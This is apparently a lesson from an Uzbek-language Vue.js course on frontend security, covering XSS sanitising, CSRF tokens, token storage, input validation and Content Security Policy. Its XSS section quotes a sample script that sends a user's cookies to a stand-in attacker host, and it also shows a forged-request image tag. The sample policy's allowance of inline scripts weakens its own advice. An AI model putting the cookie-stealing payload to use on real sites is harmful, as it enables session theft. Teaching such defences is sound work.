# 📘 35-Kun: Security Best Practices - Xavfsizlik

## 🎯 Bugungi Maqsad

Bugun Vue ilovalarni xavfsiz qilishni o'rganamiz:
- XSS (Cross-Site Scripting) himoyasi
- CSRF (Cross-Site Request Forgery) himoyasi
- Authentication xavfsizligi
- Sensitive data bilan ishlash
- Content Security Policy
- Input Validation

---

## 🤔 Nima Uchun Security Muhim?

**Haqiqiy voqea:**
2019 yilda bitta kompaniya XSS zaiflik tufayli 100,000+ foydalanuvchi ma'lumotlarini yo'qotdi.

**Xavflar:**
- 💳 Kredit karta ma'lumotlari o'g'irlanishi
- 🔐 Parollar o'g'irlanishi
- 👤 Shaxsiy ma'lumotlar tarqalishi
- 💰 Moliyaviy yo'qotishlar
- 📉 Kompaniya obro'siga zarar

---

## 🛡️ XSS (Cross-Site Scripting) Himoyasi

### XSS Nima?

XSS - bu hacker zararli JavaScript kodni saytga kiritishi.

```javascript
// Hacker shunday comment yozdi:
const maliciousComment = `
  <script>
    // Foydalanuvchi cookie larini o'g'irlash
    fetch('https://hacker.com/steal?cookie=' + document.cookie)
  </script>
`

// Agar bu to'g'ridan-to'g'ri HTML ga qo'shilsa...
// Barcha foydalanuvchilar cookie lari o'g'irlanadi!
```

### Vue ning Avtomatik Himoyasi

```vue
<script setup>
import { ref } from 'vue'

// Foydalanuvchi kiritgan ma'lumot
const userInput = ref('<script>alert("hacked!")</script>')
</script>

<template>
  <!-- ✅ XAVFSIZ - Vue avtomatik escape qiladi -->
  <p>{{ userInput }}</p>
  <!-- Natija: &lt;script&gt;alert("hacked!")&lt;/script&gt; -->
  <!-- Script ISHLAMAYDI, oddiy matn ko'rinadi -->
  
  <!-- ❌ XAVFLI - Raw HTML render qiladi -->
  <div v-html="userInput"></div>
  <!-- Script ISHLAYDI! Xavfli! -->
</template>
```

### v-html Xavfsiz Ishlatish

```bash
npm install dompurify
```

```javascript
// src/utils/sanitize.js
import DOMPurify from 'dompurify'

// Xavfsiz HTML tozalash
export function sanitizeHtml(dirty) {
  return DOMPurify.sanitize(dirty, {
    // Ruxsat etilgan teglar
    ALLOWED_TAGS: [
      'b', 'i', 'em', 'strong', 'a', 'p', 'br', 
      'ul', 'ol', 'li', 'blockquote', 'code', 'pre'
    ],
    
    // Ruxsat etilgan atributlar
    ALLOWED_ATTR: ['href', 'target', 'rel', 'class'],
    
    // Link larni xavfsiz qilish
    ALLOW_DATA_ATTR: false,
    
    // JavaScript URL larni bloklash
    FORBID_ATTR: ['onerror', 'onload', 'onclick'],
    
    // Xavfli teglarni o'chirish
    FORBID_TAGS: ['script', 'style', 'iframe', 'form', 'input']
  })
}

// URL sanitize
export function sanitizeUrl(url) {
  // Faqat http, https, mailto ruxsat
  const allowedProtocols = ['http:', 'https:', 'mailto:']
  
  try {
    const parsed = new URL(url)
    if (!allowedProtocols.includes(parsed.protocol)) {
      return '#'
    }
    return url
  } catch {
    return '#'
  }
}
```

```vue
<!-- src/components/SafeHtml.vue -->
<script setup>
import { computed } from 'vue'
import { sanitizeHtml } from '@/utils/sanitize'

const props = defineProps({
  content: {
    type: String,
    required: true
  }
})

// Sanitize qilingan content
const safeContent = computed(() => sanitizeHtml(props.content))
</script>

<template>
  <div v-html="safeContent" class="safe-html" />
</template>
```

### Attribute Injection Himoyasi

```vue
<script setup>
import { computed } from 'vue'
import { sanitizeUrl } from '@/utils/sanitize'

const props = defineProps({
  userUrl: String
})

// ❌ XAVFLI
// <a :href="userUrl">Link</a>
// Agar userUrl = "javascript:alert('hacked')" bo'lsa, xavfli!

// ✅ XAVFSIZ
const safeUrl = computed(() => sanitizeUrl(props.userUrl))
</script>

<template>
  <a :href="safeUrl" target="_blank" rel="noopener noreferrer">
    Link
  </a>
</template>
```

---

## 🔐 CSRF (Cross-Site Request Forgery) Himoyasi

### CSRF Nima?

CSRF - bu hacker foydalanuvchi nomidan so'rov yuborishi.

```html
<!-- Hacker sayti -->
<img src="https://bank.com/transfer?to=hacker&amount=1000000" />
<!-- Foydalanuvchi bank.com ga login qilgan bo'lsa, pul o'tkaziladi! -->
```

### CSRF Token

```javascript
// src/lib/axios.js
import axios from 'axios'

const api = axios.create({
  baseURL: import.meta.env.VITE_API_URL,
  withCredentials: true // Cookie yuborish uchun
})

// CSRF token olish
api.interceptors.request.use((config) => {
  // Meta tag dan token olish
  const token = document.querySelector('meta[name="csrf-token"]')?.content
  
  if (token) {
    config.headers['X-CSRF-TOKEN'] = token
  }
  
  // Yoki cookie dan
  const csrfCookie = document.cookie
    .split('; ')
    .find(row => row.startsWith('XSRF-TOKEN='))
    ?.split('=')[1]
  
  if (csrfCookie) {
    config.headers['X-XSRF-TOKEN'] = decodeURIComponent(csrfCookie)
  }
  
  return config
})

export default api
```

### SameSite Cookie

```javascript
// Server tomondan cookie o'rnatish
// Set-Cookie: session=abc123; SameSite=Strict; Secure; HttpOnly

// SameSite=Strict - faqat same-site so'rovlarda yuboriladi
// SameSite=Lax - GET so'rovlarda yuboriladi
// Secure - faqat HTTPS da
// HttpOnly - JavaScript dan o'qib bo'lmaydi
```


---

## 🔑 Authentication Xavfsizligi

### Token Saqlash

```javascript
// ❌ YOMON - localStorage XSS ga ochiq
localStorage.setItem('token', token)
// Agar XSS bo'lsa, hacker token ni o'qiy oladi

// ❌ YOMON - sessionStorage ham XSS ga ochiq
sessionStorage.setItem('token', token)

// ✅ YAXSHI - httpOnly cookie (server tomondan)
// Set-Cookie: token=abc123; HttpOnly; Secure; SameSite=Strict
// JavaScript dan o'qib bo'lmaydi!

// ✅ YAXSHI - Memory da saqlash (SPA uchun)
// Sahifa yangilanganda yo'qoladi, lekin xavfsiz
```

### Secure Auth Store

```javascript
// src/stores/auth.js
import { defineStore } from 'pinia'
import { ref, computed } from 'vue'
import api from '@/lib/axios'

export const useAuthStore = defineStore('auth', () => {
  // Token MEMORY da saqlanadi (localStorage emas!)
  const accessToken = ref(null)
  const user = ref(null)
  
  const isAuthenticated = computed(() => !!accessToken.value)
  
  // Login
  async function login(credentials) {
    const response = await api.post('/auth/login', credentials)
    
    // Access token memory da
    accessToken.value = response.data.accessToken
    user.value = response.data.user
    
    // Refresh token httpOnly cookie da (server o'rnatadi)
    // Biz uni ko'rmaymiz va ko'rishimiz shart emas
    
    // Axios ga token qo'shish
    api.defaults.headers.common['Authorization'] = `Bearer ${accessToken.value}`
  }
  
  // Token yangilash
  async function refreshAccessToken() {
    try {
      // Refresh token cookie da yuboriladi (withCredentials: true)
      const response = await api.post('/auth/refresh')
      
      accessToken.value = response.data.accessToken
      api.defaults.headers.common['Authorization'] = `Bearer ${accessToken.value}`
      
      return true
    } catch {
      // Refresh token ham yaroqsiz
      logout()
      return false
    }
  }
  
  // Logout
  async function logout() {
    try {
      // Server da session ni o'chirish
      await api.post('/auth/logout')
    } catch {
      // Ignore errors
    }
    
    // Local state tozalash
    accessToken.value = null
    user.value = null
    delete api.defaults.headers.common['Authorization']
  }
  
  // App yuklanganda token yangilash
  async function initAuth() {
    try {
      await refreshAccessToken()
      
      // User ma'lumotlarini olish
      const response = await api.get('/auth/me')
      user.value = response.data
    } catch {
      // Token yo'q yoki yaroqsiz
    }
  }
  
  return {
    accessToken,
    user,
    isAuthenticated,
    login,
    logout,
    refreshAccessToken,
    initAuth
  }
})
```

### Route Guards

```javascript
// src/router/index.js
import { createRouter, createWebHistory } from 'vue-router'
import { useAuthStore } from '@/stores/auth'

const routes = [
  {
    path: '/login',
    name: 'login',
    component: () => import('@/views/LoginView.vue'),
    meta: { guestOnly: true }
  },
  {
    path: '/dashboard',
    name: 'dashboard',
    component: () => import('@/views/DashboardView.vue'),
    meta: { requiresAuth: true }
  },
  {
    path: '/admin',
    name: 'admin',
    component: () => import('@/views/AdminView.vue'),
    meta: { requiresAuth: true, requiredRole: 'admin' }
  }
]

const router = createRouter({
  history: createWebHistory(),
  routes
})

router.beforeEach(async (to, from, next) => {
  const authStore = useAuthStore()
  
  // Auth kerak
  if (to.meta.requiresAuth) {
    if (!authStore.isAuthenticated) {
      return next({ 
        name: 'login', 
        query: { redirect: to.fullPath } 
      })
    }
    
    // Role tekshiruvi
    if (to.meta.requiredRole) {
      if (authStore.user?.role !== to.meta.requiredRole) {
        return next({ name: 'forbidden' })
      }
    }
  }
  
  // Faqat mehmonlar uchun
  if (to.meta.guestOnly && authStore.isAuthenticated) {
    return next({ name: 'dashboard' })
  }
  
  next()
})

export default router
```

---

## 🔒 Sensitive Data Handling

### Environment Variables

```bash
# .env.local (git ignore qilingan!)
VITE_API_URL=https://api.example.com
VITE_STRIPE_PUBLIC_KEY=pk_live_xxx

# ❌ XATO - bu client da ko'rinadi!
VITE_SECRET_KEY=secret_xxx

# ✅ TO'G'RI - server-side only (VITE_ prefiksi yo'q)
DATABASE_URL=postgres://...
JWT_SECRET=super_secret
```

```javascript
// Client da faqat VITE_ prefixli o'zgaruvchilar ko'rinadi
console.log(import.meta.env.VITE_API_URL) // ✅ Ko'rinadi
console.log(import.meta.env.DATABASE_URL) // ❌ undefined
```

### Input Validation (Zod)

```bash
npm install zod
```

```javascript
// src/utils/validation.js
import { z } from 'zod'

// User schema
export const userSchema = z.object({
  name: z.string()
    .min(2, 'Ism kamida 2 ta belgi bo\'lishi kerak')
    .max(50, 'Ism 50 ta belgidan oshmasligi kerak')
    .regex(/^[a-zA-Z\s]+$/, 'Faqat harflar ruxsat etilgan'),
  
  email: z.string()
    .email('Email formati noto\'g\'ri')
    .toLowerCase(),
  
  password: z.string()
    .min(8, 'Parol kamida 8 ta belgi')
    .regex(/[A-Z]/, 'Kamida bitta katta harf kerak')
    .regex(/[a-z]/, 'Kamida bitta kichik harf kerak')
    .regex(/[0-9]/, 'Kamida bitta raqam kerak')
    .regex(/[^A-Za-z0-9]/, 'Kamida bitta maxsus belgi kerak'),
  
  phone: z.string()
    .regex(/^\+998[0-9]{9}$/, 'Telefon formati: +998XXXXXXXXX')
    .optional()
})

// Login schema
export const loginSchema = z.object({
  email: z.string().email('Email noto\'g\'ri'),
  password: z.string().min(1, 'Parol kiritilishi shart')
})

// Validation funksiya
export function validate(schema, data) {
  const result = schema.safeParse(data)
  
  if (!result.success) {
    const errors = {}
    result.error.errors.forEach(err => {
      const field = err.path[0]
      errors[field] = err.message
    })
    return { success: false, errors }
  }
  
  return { success: true, data: result.data }
}
```

### Form Validation Component

```vue
<!-- src/views/RegisterView.vue -->
<script setup>
import { ref, reactive } from 'vue'
import { userSchema, validate } from '@/utils/validation'
import { useAuthStore } from '@/stores/auth'

const authStore = useAuthStore()

const form = reactive({
  name: '',
  email: '',
  password: '',
  phone: ''
})

const errors = ref({})
const isSubmitting = ref(false)

async function handleSubmit() {
  // Client-side validation
  const validation = validate(userSchema, form)
  
  if (!validation.success) {
    errors.value = validation.errors
    return
  }
  
  errors.value = {}
  isSubmitting.value = true
  
  try {
    await authStore.register(validation.data)
  } catch (error) {
    // Server-side validation errors
    if (error.response?.status === 422) {
      errors.value = error.response.data.errors
    }
  } finally {
    isSubmitting.value = false
  }
}
</script>

<template>
  <form @submit.prevent="handleSubmit" class="register-form">
    <div class="form-group">
      <label>Ism</label>
      <input 
        v-model="form.name" 
        type="text"
        :class="{ error: errors.name }"
      />
      <span v-if="errors.name" class="error-message">
        {{ errors.name }}
      </span>
    </div>
    
    <div class="form-group">
      <label>Email</label>
      <input 
        v-model="form.email" 
        type="email"
        :class="{ error: errors.email }"
      />
      <span v-if="errors.email" class="error-message">
        {{ errors.email }}
      </span>
    </div>
    
    <div class="form-group">
      <label>Parol</label>
      <input 
        v-model="form.password" 
        type="password"
        :class="{ error: errors.password }"
      />
      <span v-if="errors.password" class="error-message">
        {{ errors.password }}
      </span>
    </div>
    
    <button type="submit" :disabled="isSubmitting">
      {{ isSubmitting ? 'Kutilmoqda...' : 'Ro\'yxatdan o\'tish' }}
    </button>
  </form>
</template>
```

---

## 🛡️ Content Security Policy (CSP)

```javascript
// vite.config.js
export default defineConfig({
  server: {
    headers: {
      'Content-Security-Policy': [
        "default-src 'self'",
        "script-src 'self' 'unsafe-inline' https://cdn.example.com",
        "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com",
        "img-src 'self' data: https:",
        "font-src 'self' https://fonts.gstatic.com",
        "connect-src 'self' https://api.example.com wss://socket.example.com",
        "frame-ancestors 'none'",
        "base-uri 'self'",
        "form-action 'self'"
      ].join('; ')
    }
  }
})
```

---

## ✅ Security Checklist

```
🛡️ XSS Prevention
  □ v-html faqat sanitize qilingan content bilan
  □ User input ni escape qilish
  □ URL larni sanitize qilish
  □ DOMPurify ishlatish

🔐 CSRF Protection
  □ CSRF token ishlatish
  □ SameSite cookie attribute
  □ withCredentials: true

🔑 Authentication
  □ Token ni memory da saqlash (localStorage emas)
  □ httpOnly cookie refresh token uchun
  □ Route guards
  □ Session timeout

📝 Input Validation
  □ Client-side validation (Zod)
  □ Server-side validation
  □ Sanitize before save

🔒 Data Protection
  □ HTTPS faqat
  □ Sensitive data encrypt
  □ Environment variables

📦 Dependencies
  □ npm audit muntazam
  □ Dependencies yangilash
  □ Vulnerability scanning
```

---

## 🎯 Xulosa

| Xavf | Himoya |
|------|--------|
| XSS | DOMPurify, auto-escape |
| CSRF | Token, SameSite cookies |
| Token theft | httpOnly cookies, memory storage |
| Injection | Input validation (Zod) |
| Data leak | Environment variables, HTTPS |

---

## 🔗 Keyingi Mavzu

[36-Kun: TypeScript Integration →](../06-bosqich/36-typescript.md)
